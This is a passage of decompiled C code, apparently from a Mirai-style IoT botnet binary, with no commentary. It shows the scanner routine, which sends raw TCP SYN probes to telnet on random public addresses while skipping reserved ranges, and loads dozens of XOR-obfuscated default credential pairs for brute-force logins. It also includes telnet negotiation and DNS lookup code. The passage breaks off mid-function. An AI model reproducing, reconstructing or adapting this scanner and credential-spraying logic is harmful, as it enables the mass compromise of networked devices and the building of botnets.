  local_44.sa_data[8] = '\0';
  local_44.sa_data[9] = '\0';
  iVar18 = util_strlen(pcVar17);
  uVar7 = rand_next();
  uVar19 = (uint)((ulonglong)uVar7 * 0x800080008001 >> 0x2f);
  util_zero(&local_44);
  local_44.sa_data[2] = '\b';
  local_44.sa_data[3] = '\b';
  local_44.sa_data[4] = '\b';
  local_44.sa_data[5] = '\b';
  local_44.sa_family = 2;
  local_44.sa_data[0] = '\0';
  local_44.sa_data[1] = '5';
  local_8c4 = (undefined2)uVar19;
  local_8c2 = 1;
  local_8c0 = 0x100;
  (local_8b7 + iVar6)[0] = '\0';
  (local_8b7 + iVar6)[1] = '\x01';
  (local_8b7 + iVar6 + 2)[0] = '\0';
  (local_8b7 + iVar6 + 2)[1] = '\x01';
  uVar7 = 0xffffffff;
  iVar6 = 1;
  do {
    if (uVar7 != 0xffffffff) {
      close(uVar7);
    }
    uVar7 = socket(2,2,0);
    if (uVar7 == 0xffffffff) {
      sleep(1);
    }
    else {
      iVar8 = connect(uVar7,&local_44,0x10);
      if ((iVar8 == -1) || (iVar8 = send(uVar7,&local_8c4,iVar18 + 0x11,0x4000), iVar8 == -1)) {
        sleep(iVar8 + 2);
      }
      else {
        uVar9 = fcntl(3,uVar7,0);
        fcntl(4,uVar7,uVar9 | 0x800);
        local_c4.fds_bits[0] = 0;
        iVar8 = 4;
        do {
          *(undefined4 *)((int)local_c4.fds_bits + iVar8) = 0;
          iVar8 = iVar8 + 4;
        } while (iVar8 != 0x80);
        uVar9 = uVar7 >> 5;
        local_c4.fds_bits[uVar9] = local_c4.fds_bits[uVar9] | 1 << (uVar7 & 0x1f);
        local_34.tv_sec = 5;
        local_34.tv_usec = 0;
        iVar8 = select(uVar7 + 1,&local_c4,(fd_set *)0x0,(fd_set *)0x0,&local_34);
        if (iVar8 == -1) goto LAB_00014a3c;
        if (iVar8 != 0) {
          if ((local_c4.fds_bits[uVar9] >> (uVar7 & 0x1f) & 1U) == 0) goto LAB_00014a3c;
          uVar9 = recvfrom(uVar7,auStack_10c4,0x800,0x4000,(sockaddr *)0x0,(socklen_t *)0x0);
          iVar8 = util_strlen(pcVar17);
          if (iVar8 + 0x11U <= uVar9) {
            pcVar17 = acStack_10b8;
            iVar8 = util_strlen(pcVar17);
            pbVar13 = abStack_10b3 + iVar8;
            if (((uint)auStack_10c4[0] == (uVar19 & 0xffff)) && (auStack_10c4[3] != 0)) {
              uVar16 = auStack_10c4[3] >> 8 | auStack_10c4[3] << 8;
              break;
            }
          }
        }
      }
    }
    if (iVar6 == 5) goto LAB_00014a3c;
    iVar6 = iVar6 + 1;
  } while( true );
LAB_00014ab4:
  uVar5 = local_2c;
  uVar16 = uVar16 - 1;
  if (uVar16 == 0xffff) {
LAB_00014a3c:
    close(uVar7);
    if (*__ptr == 0) {
      if (*(void **)(__ptr + 4) != (void *)0x0) {
        free(*(void **)(__ptr + 4));
      }
      free(__ptr);
      __ptr = (byte *)0x0;
    }
    return __ptr;
  }
  bVar4 = false;
  iVar6 = 1;
  pbVar12 = pbVar13;
  while (uVar19 = (uint)*pbVar12, uVar19 != 0) {
    while (0xbf < uVar19) {
      pbVar12 = (byte *)((int)auStack_10c4 + uVar19 * 0x100 + (uint)pbVar12[1] + -0xc000);
      uVar19 = (uint)*pbVar12;
      bVar4 = true;
      if (uVar19 == 0) goto LAB_00014b10;
    }
    pbVar12 = pbVar12 + 1;
    if (!bVar4) {
      iVar6 = iVar6 + 1;
    }
  }
LAB_00014b10:
  if (bVar4) {
    iVar6 = iVar6 + 1;
  }
  pbVar12 = pbVar13 + iVar6 + 10;
  if ((CONCAT11(pbVar13[iVar6 + 1],pbVar13[iVar6]) != 0x100) ||
     (*(short *)(pbVar13 + iVar6 + 2) != 0x100)) {
    bVar4 = false;
    uVar19 = 1;
    pbVar13 = pbVar12;
    while (uVar9 = (uint)*pbVar13, uVar9 != 0) {
      while (0xbf < uVar9) {
        pbVar13 = (byte *)((int)auStack_10c4 + uVar9 * 0x100 + (uint)pbVar13[1] + -0xc000);
        uVar9 = (uint)*pbVar13;
        bVar4 = true;
        if (uVar9 == 0) goto LAB_00014b7c;
      }
      pbVar13 = pbVar13 + 1;
      if (!bVar4) {
        uVar19 = uVar19 + 1;
      }
    }
LAB_00014b7c:
    if (bVar4) {
      uVar19 = uVar19 + 1;
    }
LAB_00014b84:
    pbVar13 = pbVar12 + uVar19;
    goto LAB_00014ab4;
  }
  uVar19 = ((uint)*(ushort *)(pbVar13 + iVar6 + 8) << 0x10) >> 8 & 0xff00 |
           ((uint)*(ushort *)(pbVar13 + iVar6 + 8) << 0x10) >> 0x18;
  if (uVar19 != 4) goto LAB_00014b84;
  pbVar1 = pbVar13 + iVar6 + 10;
  local_2c = CONCAT31(local_2c._1_3_,*pbVar1);
  local_2c = CONCAT22(SUB42(uVar5,2),*(undefined2 *)pbVar1);
  local_2c = CONCAT13(SUB41(uVar5,3),*(undefined3 *)pbVar1);
  local_2c = *(undefined4 *)pbVar1;
  pvVar10 = realloc(*(void **)(__ptr + 4),(*__ptr + 1) * 4);
  bVar3 = *__ptr;
  *(undefined4 *)((int)pvVar10 + (uint)bVar3 * 4) = local_2c;
  *(void **)(__ptr + 4) = pvVar10;
  *__ptr = bVar3 + 1;
  pbVar13 = pbVar12 + (((uint)*(ushort *)(pbVar13 + iVar6 + 8) << 0x10) >> 8 & 0xff00 |
                      ((uint)*(ushort *)(pbVar13 + iVar6 + 8) << 0x10) >> 0x18);
  goto LAB_00014ab4;
}

// ---- scanner_kill @ 00014c80 ----

void scanner_kill(void)

{
  kill(*DAT_00014ca4,9);
  return;
}

// ---- setup_connection @ 00014ca8 ----

void setup_connection(int param_1)

{
  int iVar1;
  uint uVar2;
  undefined4 uVar3;
  sockaddr local_20;
  
  local_20.sa_family = 0;
  local_20.sa_data[0] = '\0';
  local_20.sa_data[1] = '\0';
  local_20.sa_data[2] = '\0';
  local_20.sa_data[3] = '\0';
  local_20.sa_data[4] = '\0';
  local_20.sa_data[5] = '\0';
  local_20.sa_data[6] = '\0';
  local_20.sa_data[7] = '\0';
  local_20.sa_data[8] = '\0';
  local_20.sa_data[9] = '\0';
  local_20.sa_data[10] = '\0';
  local_20.sa_data[0xb] = '\0';
  local_20.sa_data[0xc] = '\0';
  local_20.sa_data[0xd] = '\0';
  if (*(int *)(param_1 + 4) != -1) {
    close(*(int *)(param_1 + 4));
  }
  iVar1 = socket(2,1,0);
  *(int *)(param_1 + 4) = iVar1;
  if (iVar1 != -1) {
    *(undefined4 *)(param_1 + 0x18) = 0;
    util_zero(param_1 + 0x1c,0x100);
    iVar1 = *(int *)(param_1 + 4);
    uVar2 = fcntl(iVar1,3,0);
    fcntl(iVar1,4,uVar2 | 0x800);
    uVar3 = *DAT_00014d6c;
    *(undefined4 *)(param_1 + 0xc) = 1;
    *(undefined4 *)(param_1 + 8) = uVar3;
    local_20.sa_data._2_4_ = *(undefined4 *)(param_1 + 0x10);
    local_20.sa_data._0_2_ = *(undefined2 *)(param_1 + 0x14);
    local_20.sa_family = 2;
    connect(*(int *)(param_1 + 4),&local_20,0x10);
  }
  return;
}

// ---- add_auth_entry @ 00014d70 ----

void add_auth_entry(undefined4 param_1,undefined4 param_2,short param_3)

{
  short sVar1;
  int *piVar2;
  int *piVar3;
  short *psVar4;
  void *pvVar5;
  int iVar6;
  void *pvVar7;
  int iVar8;
  int iVar9;
  int iVar10;
  int iVar11;
  
  piVar3 = DAT_00014ec8;
  piVar2 = DAT_00014ec4;
  pvVar5 = realloc((void *)*DAT_00014ec8,(*DAT_00014ec4 + 1) * 0x10);
  iVar9 = *piVar2;
  *piVar3 = (int)pvVar5;
  iVar6 = util_strlen(param_1);
  pvVar7 = malloc(iVar6 + 1U);
  util_memcpy(pvVar7,param_1,iVar6 + 1U);
  if (0 < iVar6) {
    iVar10 = 0;
    do {
      *(byte *)(iVar10 + (int)pvVar7) = *(byte *)(iVar10 + (int)pvVar7) ^ 4;
      iVar10 = iVar10 + 1;
    } while (iVar10 != iVar6);
  }
  iVar10 = *piVar2;
  *(char *)(iVar10 * 0x10 + *piVar3 + 0xc) = (char)iVar6;
  *(void **)((int)pvVar5 + iVar9 * 0x10) = pvVar7;
  iVar9 = *piVar3;
  iVar6 = util_strlen(param_2);
  pvVar5 = malloc(iVar6 + 1U);
  util_memcpy(pvVar5,param_2,iVar6 + 1U);
  if (0 < iVar6) {
    iVar11 = 0;
    do {
      *(byte *)(iVar11 + (int)pvVar5) = *(byte *)(iVar11 + (int)pvVar5) ^ 4;
      iVar11 = iVar11 + 1;
    } while (iVar11 != iVar6);
  }
  iVar8 = *piVar2;
  iVar11 = iVar8 * 0x10;
  *(char *)(iVar11 + *piVar3 + 0xd) = (char)iVar6;
  psVar4 = DAT_00014ecc;
  sVar1 = *DAT_00014ecc;
  param_3 = param_3 + sVar1;
  iVar11 = iVar11 + *piVar3;
  *(short *)(iVar11 + 10) = param_3;
  *(short *)(iVar11 + 8) = sVar1;
  *(void **)(iVar10 * 0x10 + iVar9 + 4) = pvVar5;
  *piVar2 = iVar8 + 1;
  *psVar4 = param_3;
  return;
}

// ---- scanner_init @ 00014ed0 ----

void scanner_init(void)

{
  byte *pbVar1;
  byte *pbVar2;
  undefined2 uVar3;
  __pid_t _Var4;
  int iVar5;
  time_t tVar6;
  void *pvVar7;
  uint uVar8;
  uint uVar9;
  int *piVar10;
  ssize_t sVar11;
  undefined4 uVar12;
  undefined1 *puVar13;
  undefined4 uVar14;
  uint uVar15;
  uint uVar16;
  int *__buf;
  uint extraout_r1;
  int extraout_r1_00;
  size_t __n;
  char cVar17;
  byte bVar18;
  int iVar19;
  char *pcVar20;
  int *piVar21;
  int *piVar22;
  undefined4 *puVar23;
  int *piVar24;
  uint uVar25;
  int iVar26;
  bool bVar27;
  int local_758;
  undefined1 auStack_74a [9];
  char local_741;
  uint local_73e;
  int local_73a;
  short local_736;
  ushort local_734;
  uint local_72e;
  byte local_729;
  fd_set local_160;
  fd_set local_e0;
  sockaddr local_60;
  int aiStack_4d [2];
  timeval local_44;
  socklen_t local_3c;
  uint local_38;
  int local_34;
  undefined1 auStack_2d [3];
  undefined2 local_2a [3];
  
  _Var4 = fork();
  *DAT_00015ed4 = _Var4;
  if (0 < _Var4 || _Var4 == -1) {
    return;
  }
  iVar5 = util_local_addr();
  *DAT_00015ed8 = iVar5;
  rand_init();
  tVar6 = time((time_t *)0x0);
  *DAT_00015edc = tVar6;
  pvVar7 = calloc(0x80,0x120);
  *DAT_00015ee0 = (int)pvVar7;
  local_34 = 0;
  do {
    iVar26 = *DAT_00015ee0;
    iVar5 = local_34 * 0x120;
    iVar19 = local_34 * 0x120;
    local_34 = local_34 + 1;
    *(undefined4 *)(iVar5 + iVar26 + 4) = 0xffffffff;
    *(undefined4 *)(iVar19 + iVar26 + 0xc) = 0;
  } while (local_34 < 0x80);
  iVar5 = socket(2,3,6);
  *DAT_00015ee4 = iVar5;
  if (iVar5 != -1) {
    uVar8 = fcntl(iVar5,3,0);
    fcntl(iVar5,4,uVar8 | 0x800);
    local_34 = 1;
    iVar5 = setsockopt(*DAT_00015ee4,0,3,&local_34,4);
    if (iVar5 == 0) {
      do {
        uVar8 = rand_next();
        pbVar1 = DAT_00015ee8;
      } while (((uVar8 << 0x10) >> 0x18 | (uVar8 & 0xff) << 8) < 0x400);
      *DAT_00015ee8 = *DAT_00015ee8 & 0xf5 | 5;
      *pbVar1 = *pbVar1 & 0x4f | 0x40;
      pbVar1[2] = 0;
      pbVar1[3] = 0x28;
      uVar3 = rand_next();
      iVar5 = DAT_00015eec;
      pbVar1 = DAT_00015ee8;
      bVar18 = *(byte *)(DAT_00015eec + 0xc);
      *(undefined2 *)(DAT_00015ee8 + 4) = uVar3;
      pbVar1[8] = 0x40;
      pbVar1[9] = 6;
      *(byte *)(iVar5 + 0xc) = bVar18 & 0x5f | 0x50;
      *(undefined2 *)(iVar5 + 2) = 0x1700;
      *(short *)(pbVar1 + 0x14) = (short)uVar8;
      uVar3 = rand_next();
      iVar5 = DAT_00015eec;
      pbVar1 = (byte *)(DAT_00015eec + 0xd);
      *(undefined2 *)(DAT_00015eec + 0xe) = uVar3;
      uVar14 = DAT_00015ef0;
      *(byte *)(iVar5 + 0xd) = *pbVar1 | 2;
      add_auth_entry(DAT_00015ef4,uVar14,10);
      add_auth_entry(DAT_00015ef4,DAT_00015ef8,10);
      add_auth_entry(DAT_00015ef4,DAT_00015efc,10);
      add_auth_entry(DAT_00015f00,DAT_00015f00,1);
      add_auth_entry(DAT_00015f04,DAT_00015f04,1);
      add_auth_entry(DAT_00015f08,DAT_00015f08,1);
      add_auth_entry(DAT_00015f0c,DAT_00015f0c,1);
      add_auth_entry(DAT_00015f10,DAT_00015f10,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f14,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f18,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f1c,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f20,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f24,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f28,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f2c,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f30,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f34,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f38,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f3c,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f40,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f44,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f48,1);
      add_auth_entry(DAT_00015ef4,DAT_00015ef4,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f4c,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f00,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f50,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f54,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f58,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f5c,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f60,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f64,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f68,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f6c,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f04,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f70,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f74,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f78,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f7c,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f80,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f84,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f88,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f8c,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f90,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f94,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f98,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f9c,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fa0,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fa4,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fa8,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fac,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fb0,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fb4,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fb8,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fbc,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fc0,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fc4,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fc8,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fcc,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fd0,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fd4,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fd8,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fdc,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fe0,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fe4,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fe8,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fec,1);
      add_auth_entry(DAT_00015ef4,DAT_00015ff0,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f08,1);
      add_auth_entry(DAT_00015ef4,DAT_00015ff4,1);
      add_auth_entry(DAT_00015ef4,DAT_00015ff8,1);
      add_auth_entry(DAT_00015ef4,DAT_00015ffc,1);
      add_auth_entry(DAT_00015ef4,DAT_00016000,1);
      add_auth_entry(DAT_00015ef4,DAT_00016004,1);
      do {
        iVar5 = *DAT_00015edc;
        if (local_758 != iVar5) {
          local_34 = 0;
          do {
            local_60.sa_data[10] = '\0';
            local_60.sa_data[0xb] = '\0';
            local_60.sa_data[0xc] = '\0';
            local_60.sa_data[0xd] = '\0';
            local_60.sa_family = 0;
            local_60.sa_data[0] = '\0';
            local_60.sa_data[1] = '\0';
            local_60.sa_data[2] = '\0';
            local_60.sa_data[3] = '\0';
            local_60.sa_data[4] = '\0';
            local_60.sa_data[5] = '\0';
            local_60.sa_data[6] = '\0';
            local_60.sa_data[7] = '\0';
            local_60.sa_data[8] = '\0';
            local_60.sa_data[9] = '\0';
            uVar3 = rand_next();
            pbVar1 = DAT_00015ee8;
            iVar19 = *DAT_00015ed8;
            *(undefined2 *)(DAT_00015ee8 + 4) = uVar3;
            *(int *)(pbVar1 + 0xc) = iVar19;
            do {
              do {
                do {
                  do {
                    uVar9 = rand_next();
                    pbVar1 = DAT_00015ee8;
                    uVar15 = uVar9 & 0xff;
                    uVar25 = uVar9 >> 8 & 0xff;
                  } while (uVar15 == 0 || uVar15 == 0x7f);
                } while (uVar15 == 3);
                bVar27 = 0x37 < uVar15;
                if (uVar15 != 0x38) {
                  bVar27 = uVar15 != 0xf;
                }
              } while ((((!bVar27 || (uVar15 == 0x38 || uVar15 == 0x10)) || (uVar15 == 10)) ||
                       (uVar15 == 0xc0 && uVar25 == 0xa8)) ||
                      (((((0xf < uVar25 && uVar15 == 0xac && (uVar25 < 0x20)) ||
                         ((0x3f < uVar25 && uVar15 == 100 && (uVar25 < 0x7f)))) ||
                        (uVar15 == 0xa9 && uVar25 == 0xff)) ||
                       (((0x11 < uVar25 && uVar15 == 0xc6 && (uVar25 < 0x14)) || (0xdf < uVar15)))))
                      );
              bVar27 = 10 < uVar15;
              if (uVar15 != 0xb) {
                bVar27 = uVar15 != 6;
              }
            } while ((((!bVar27 || (uVar15 == 0xb || uVar15 == 7)) ||
                      (uVar15 == 0x16 || uVar15 == 0x15)) || (uVar15 == 0x1c || uVar15 == 0x1a)) ||
                    (((uVar15 == 0x1e || uVar15 == 0x1d || (uVar15 == 0x37 || uVar15 == 0x21)) ||
                     (uVar15 == 0xd7 || uVar15 == 0xd6))));
            *(uint *)(DAT_00015ee8 + 0x10) =
                 uVar15 | (uVar25 << 0x10) >> 8 | (uVar9 >> 0x10 & 0xff) << 0x10 |
                 uVar9 & 0xff000000;
            pbVar1[10] = 0;
            pbVar1[0xb] = 0;
            uVar3 = checksum_generic(pbVar1,0x14);
            pbVar2 = DAT_00015ee8;
            pbVar1 = DAT_00015ee8 + 0x10;
            *(undefined2 *)(DAT_00015ee8 + 10) = uVar3;
            iVar19 = DAT_00015eec;
            *(undefined4 *)(DAT_00015eec + 4) = *(undefined4 *)pbVar1;
            *(undefined2 *)(iVar19 + 2) = 0x1700;
            *(undefined2 *)(iVar19 + 0x10) = 0;
            uVar3 = checksum_tcpudp(pbVar2,pbVar2 + 0x14,0x1400,0x14);
            pbVar1 = DAT_00015ee8;
            iVar19 = *DAT_00015ee4;
            local_60.sa_data._2_4_ = *(undefined4 *)(DAT_00015ee8 + 0x10);
            *(undefined2 *)(DAT_00015eec + 0x10) = uVar3;
            local_60.sa_data._0_2_ = *(undefined2 *)(DAT_00015eec + 2);
            local_60.sa_family = 2;
            sendto(iVar19,pbVar1,0x28,0x4000,&local_60,0x10);
            local_34 = local_34 + 1;
            local_758 = iVar5;
          } while (local_34 < 0x180);
        }
        piVar10 = __GI___errno_location();
        iVar5 = 0;
        while( true ) {
          do {
            *piVar10 = 0;
            uVar9 = recvfrom(*DAT_00015ee4,auStack_74a,0x5ea,0x4000,(sockaddr *)0x0,(socklen_t *)0x0
                            );
            if (((int)uVar9 < 1) || (*piVar10 == 0xb)) goto LAB_0001595c;
          } while (((((uVar9 < 0x28) ||
                     ((((local_73a != *DAT_00015ed8 || (local_741 != '\x06')) ||
                       (local_736 != 0x1700)) ||
                      (((uint)local_734 != (uVar8 & 0xffff) || ((local_729 & 2) == 0)))))) ||
                    ((local_729 & 0x10) == 0)) || (((local_729 & 4) != 0 || ((local_729 & 1) != 0)))
                   ) || (uVar9 = (local_72e >> 0x18 | (local_72e & 0xff0000) >> 8 |
                                  (local_72e & 0xff00) << 8 | local_72e << 0x18) - 1,
                        (uVar9 >> 0x18 | (uVar9 & 0xff0000) >> 8 | (uVar9 & 0xff00) << 8 |
                        uVar9 * 0x1000000) != local_73e));
          if (0x7f < iVar5) break;
          iVar19 = iVar5 * 0x120 + *DAT_00015ee0;
          if (*(int *)(iVar19 + 0xc) != 0) {
            iVar26 = *DAT_00015ee0 + (iVar5 + 1) * 0x120;
            do {
              iVar19 = iVar26;
              iVar5 = iVar5 + 1;
              if (iVar5 == 0x80) goto LAB_0001595c;
              iVar26 = iVar19 + 0x120;
            } while (*(int *)(iVar19 + 0xc) != 0);
          }
          if (iVar19 == 0) break;
          *(uint *)(iVar19 + 0x10) = local_73e;
          *(undefined2 *)(iVar19 + 0x14) = 0x1700;
          setup_connection();
        }
LAB_0001595c:
        local_e0.fds_bits[0] = 0;
        iVar5 = 4;
        do {
          iVar19 = iVar5 + 4;
          *(undefined4 *)((int)local_e0.fds_bits + iVar5) = 0;
          iVar5 = iVar19;
        } while (iVar19 != 0x80);
        local_160.fds_bits[0] = 0;
        iVar5 = 4;
        do {
          iVar19 = iVar5 + 4;
          *(undefined4 *)((int)local_160.fds_bits + iVar5) = 0;
          iVar5 = iVar19;
        } while (iVar19 != 0x80);
        uVar15 = 0;
        uVar9 = 0;
        local_34 = 0;
        do {
          iVar5 = local_34 * 0x120 + *DAT_00015ee0;
          uVar25 = *(uint *)(iVar5 + 0xc);
          if (uVar25 < 2) {
            uVar16 = 5;
          }
          else {
            uVar16 = 0x1e;
          }
          if (uVar25 != 0) {
            if (uVar16 < (uint)(*DAT_00015edc - *(int *)(iVar5 + 8))) {
              close(*(int *)(iVar5 + 4));
              uVar16 = *(uint *)(iVar5 + 0xc);
              uVar25 = uVar16;
              if (uVar16 < 3) {
                uVar25 = 0;
              }
              *(undefined4 *)(iVar5 + 4) = 0xffffffff;
              if (uVar16 < 3) {
                *(uint *)(iVar5 + 0xc) = uVar25;
                *(char *)(iVar5 + 0x11c) = (char)uVar25;
              }
              else {
                cVar17 = *(char *)(iVar5 + 0x11c) + '\x01';
                *(char *)(iVar5 + 0x11c) = cVar17;
                if (cVar17 == '\x1e') {
                  *(undefined4 *)(iVar5 + 0xc) = 0;
                  *(undefined1 *)(iVar5 + 0x11c) = 0;
                }
                else {
                  setup_connection(iVar5);
                }
              }
            }
            else if (uVar25 == 1) {
              uVar25 = *(uint *)(iVar5 + 4);
              if ((int)uVar9 < (int)uVar25) {
                uVar9 = uVar25;
              }
              local_160.fds_bits[uVar25 >> 5] =
                   local_160.fds_bits[uVar25 >> 5] | 1 << (uVar25 & 0x1f);
            }
            else {
              uVar25 = *(uint *)(iVar5 + 4);
              local_e0.fds_bits[uVar25 >> 5] = local_e0.fds_bits[uVar25 >> 5] | 1 << (uVar25 & 0x1f)
              ;
              if ((int)uVar15 < (int)uVar25) {
                uVar15 = uVar25;
              }
            }
          }
          local_34 = local_34 + 1;
        } while (local_34 < 0x80);
        local_44.tv_sec = 1;
        if ((int)uVar9 < (int)uVar15) {
          uVar9 = uVar15;
        }
        local_44.tv_usec = 0;
        select(uVar9 + 1,&local_e0,&local_160,(fd_set *)0x0,&local_44);
        tVar6 = time((time_t *)0x0);
        local_34 = 0;
        *DAT_00015edc = tVar6;
        do {
          piVar22 = (int *)(local_34 * 0x120 + *DAT_00015ee0);
          uVar9 = piVar22[1];
          if (uVar9 != 0xffffffff) {
            iVar5 = (uVar9 >> 5) * 4;
            uVar15 = uVar9 & 0x1f;
            if ((local_160.fds_bits[uVar9 >> 5] >> uVar15 & 1U) != 0) {
              local_3c = 4;
              local_38 = 0;
              iVar5 = getsockopt(uVar9,1,4,&local_38,&local_3c);
              if (iVar5 != 0 || local_38 != 0) {
                close(piVar22[1]);
                piVar22[3] = 0;
                piVar22[1] = -1;
                *(undefined1 *)(piVar22 + 0x47) = 0;
                goto LAB_00015c74;
              }
              piVar22[3] = 2;
              uVar14 = rand_next();
              __aeabi_uidivmod(uVar14,*DAT_00016014);
              if (0 < *DAT_00016018) {
                iVar19 = *DAT_0001601c;
                iVar5 = 0;
                do {
                  if (((uint)*(ushort *)(iVar19 + 8) <= (extraout_r1 & 0xffff)) &&
                     ((extraout_r1 & 0xffff) < (uint)*(ushort *)(iVar19 + 10))) goto LAB_00016924;
                  iVar5 = iVar5 + 1;
                  iVar19 = iVar19 + 0x10;
                } while (iVar5 != *DAT_00016018);
              }
              iVar19 = 0;
LAB_00016924:
              uVar15 = piVar22[1] & 0x1f;
              iVar5 = ((uint)piVar22[1] >> 5) << 2;
              *piVar22 = iVar19;
              piVar22[6] = 0;
            }
            if ((*(int *)((int)local_e0.fds_bits + iVar5) >> uVar15 & 1U) != 0) {
LAB_00015b5c:
              iVar5 = piVar22[3];
switchD_00015bec_default:
              if (iVar5 != 0) {
                if (piVar22[6] == 0x100) {
                  memmove(piVar22 + 7,piVar22 + 0x17,0xc0);
                  piVar22[6] = piVar22[6] + -0x40;
                }
                piVar24 = piVar22 + 7;
                *piVar10 = 0;
                pcVar20 = (char *)((int)piVar24 + piVar22[6]);
                sVar11 = recv(piVar22[1],pcVar20,0x100 - piVar22[6],0x4000);
                if (0 < sVar11) {
                  iVar5 = 0;
                  do {
                    if (pcVar20[iVar5] == '\0') {
                      pcVar20[iVar5] = 'A';
                    }
                    iVar5 = iVar5 + 1;
                  } while (iVar5 != sVar11);
LAB_00015bc8:
                  tVar6 = *DAT_00015edc;
                  piVar22[6] = piVar22[6] + sVar11;
                  piVar22[2] = tVar6;
                  do {
                    iVar5 = piVar22[3];
                    switch(iVar5) {
                    case 2:
                      iVar5 = piVar22[6];
                      piVar21 = piVar24;
                      for (iVar19 = 0; iVar19 < iVar5; iVar19 = iVar19 + 2) {
                        while( true ) {
                          if ((char)*piVar21 != -1) goto LAB_0001661c;
                          pcVar20 = (char *)((int)piVar21 + 1);
                          if ((char *)((int)piVar24 + iVar5) <= pcVar20) goto LAB_0001661c;
                          if (*(char *)((int)piVar21 + 1) == -1) break;
                          if (*(char *)((int)piVar21 + 1) == -3) {
                            __buf = aiStack_4d;
                            memcpy(auStack_2d,DAT_00016008,3);
                            memcpy(__buf,DAT_0001600c,9);
                            if ((char *)((int)piVar24 + piVar22[6]) <= (char *)((int)piVar21 + 2))
                            goto LAB_0001661c;
                            if (*(char *)((int)piVar21 + 2) != '\x1f') {
                              if ((char)*piVar21 == -3) {
                                *(char *)piVar21 = -4;
                              }
                              else if ((char)*piVar21 == -5) {
                                *(char *)piVar21 = -3;
                              }
                              goto LAB_000165b4;
                            }
                            send(piVar22[1],auStack_2d,3,0x4000);
                            iVar5 = piVar22[1];
                            __n = 9;
                          }
                          else {
                            if ((char *)((int)piVar24 + iVar5) <= (char *)((int)piVar21 + 2))
                            goto LAB_0001661c;
LAB_000165b4:
                            if (*pcVar20 == -3) {
                              *pcVar20 = -4;
                            }
                            else if (*pcVar20 == -5) {
                              *pcVar20 = -3;
                            }
                            if (*(char *)((int)piVar21 + 2) == -3) {
                              *(char *)((int)piVar21 + 2) = -4;
                            }
                            else if (*(char *)((int)piVar21 + 2) == -5) {
                              *(char *)((int)piVar21 + 2) = -3;
                            }
                            iVar5 = piVar22[1];
                            __n = 3;
                            __buf = piVar21;
                          }
                          send(iVar5,__buf,__n,0x4000);
                          iVar5 = piVar22[6];
                          iVar19 = iVar19 + 3;
                          piVar21 = (int *)((int)piVar21 + 3);
                          if (iVar5 <= iVar19) goto LAB_0001661c;
                        }
                        piVar21 = (int *)((int)piVar21 + 2);
                      }
LAB_0001661c:
                      if (0 < iVar19) {
                        piVar22[3] = 3;
                      }
                      goto LAB_00016550;
                    case 3:
                      iVar5 = piVar22[6];
                      iVar19 = iVar5 + -1;
                      if (iVar19 < 1) {
LAB_000163ec:
                        table_unlock_val(0x26);
                        table_unlock_val(0x27);
                        uVar14 = table_retrieve_val(0x26,&local_3c);
                        uVar12 = table_retrieve_val(0x27,&local_3c);
                        iVar19 = util_memsearch(piVar24,piVar22[6],uVar14,local_3c - 1);
                        iVar19 = iVar19 + 1;
                        if (iVar19 != 0) {
                          iVar19 = 1;
                        }
                        if (iVar19 == 0) {
                          iVar19 = util_memsearch(piVar24,piVar22[6],uVar12,local_3c - 1);
                          iVar19 = iVar19 + 1;
                          if (iVar19 != 0) {
                            iVar19 = 1;
                          }
                          if (iVar19 == 0) {
                            table_lock_val(0x26);
                            table_lock_val(0x27);
                            iVar5 = piVar22[3];
                            goto switchD_00015bec_default;
                          }
                        }
                        table_lock_val(0x26);
                        table_lock_val(0x27);
                        if (iVar19 < 1) goto LAB_00016550;
                      }
                      else {
